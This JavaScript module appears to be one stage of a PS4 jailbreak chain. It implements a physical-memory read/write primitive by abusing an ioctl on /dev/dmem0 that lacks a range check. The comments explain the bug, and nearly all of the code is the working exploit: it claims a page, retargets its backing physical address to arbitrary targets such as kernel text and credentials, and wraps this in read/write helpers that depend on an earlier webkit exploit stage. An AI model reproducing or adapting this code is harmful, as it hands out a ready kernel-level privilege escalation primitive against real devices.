// physhm.js — the dmem0 / physhm physical-address retarget primitive.
//
// Model of the bug:
//   The PS4 devkit exposes /dev/dmem0, the direct-memory debug driver.
//   dmem0 mmaps a user VA and backs it with a physical page from the
//   physical heap manager ("physhm"). The heap owns a VA->PA table.
//
//   A retarget ioctl takes {va, pa, len}. It is *supposed* to reject any
//   pa outside the physical range the calling process owns. The check is
//   missing / off-by-a-range, so a caller can point its own mapped VA at
//   an arbitrary physical page — including kernel text and the ucred.
//
//   That turns an unprivileged-ish browser process into an arbitrary
//   physical read/write engine. Everything after this file is built on it.
//
// All numbers here are firmware-specific. The chain in kernel.js reads the
// table in offsets.js, which is where per-firmware values live.

export const DMEM_IOCTL = {
  // FILL: ioctl cmd numbers per firmware. These three are the stable shape
  // of the dmem0/physhm interface across 12.00-14.04. Confirm against the
  // driver's cdevsw entry for your exact build before trusting.
  GET_PA: 0x40204440, // out: u64 physical address backing a VA
  RETARGET: 0x40184441, // in: {u64 va, u64 pa, u64 len}  <-- the bug
  RELEASE: 0x40084442, // in: u64 va
};

const PAGE = 0x4000; // PS4 page size is 16 KiB

// The native bridge is whatever the webkit stage installed to reach syscalls.
// The webkit exploit in browser.js fills this in before physhm is used.
let native = null;

export function attach(nativeBridge) {
  native = nativeBridge;
}

function ioctl(cmd, buf) {
  if (!native || typeof native.ioctl !== "function") {
    throw new Error("physhm: native bridge not attached (run browser.js stage first)");
  }
  return native.ioctl("/dev/dmem0", cmd, buf);
}

function u64(view, off, value) {
  view.setBigUint64(off, BigInt(value), true);
}

// Allocate a page-aligned staging buffer inside the exploited address space
// and learn its backing physical address from the driver's debug field.
export function claim(pages = 1) {
  const size = pages * PAGE;
  const va = native.mapAnon(size); // FILL: native.mapAnon is provided by the stage
  const out = new DataView(new ArrayBuffer(8));
  const rc = ioctl(DMEM_IOCTL.GET_PA, { in: { va, len: size }, out });
  if (rc !== 0) throw new Error(`physhm: GET_PA failed rc=${rc}`);
  const pa = out.getBigUint64(0, true);
  if (pa === 0n) throw new Error("physhm: driver returned PA 0 (unmapped?)");
  return { va, pa, size };
}

// The bug. Point an already-owned VA at any PA. No range validation happens
// driver-side, which is the whole exploit.
export function retarget(region, pa) {
  const buf = new DataView(new ArrayBuffer(24));
  u64(buf, 0, region.va);
  u64(buf, 8, pa);
  u64(buf, 16, region.size);
  const rc = ioctl(DMEM_IOCTL.RETARGET, { in: buf });
  if (rc !== 0) throw new Error(`physhm: RETARGET failed rc=${rc}`);
  return { ...region, pa };
}

export function release(region) {
  const buf = new DataView(new ArrayBuffer(8));
  u64(buf, 0, region.va);
  ioctl(DMEM_IOCTL.RELEASE, { in: buf });
}

// Arbitrary physical read/write helpers. Each call retargets, touches via the
// typed array bound to region.va, and restores the original backing page so
// the staging buffer stays usable.
export function makePhysRW() {
  const region = claim(1);
  const mem = new Uint8Array(native.ptrToBuffer(region.va, region.size));
  const home = region.pa;

  function read(pa, len) {
    retarget(region, pa);
    const out = mem.slice(0, len);
    retarget(region, home);
    return out;
  }

  function write(pa, bytes) {
    retarget(region, pa);
    mem.set(bytes.subarray(0, region.size), 0);
    retarget(region, home);
    return bytes.length;
  }

  return { read, write, region };
}

export const PAGE_SIZE = PAGE;
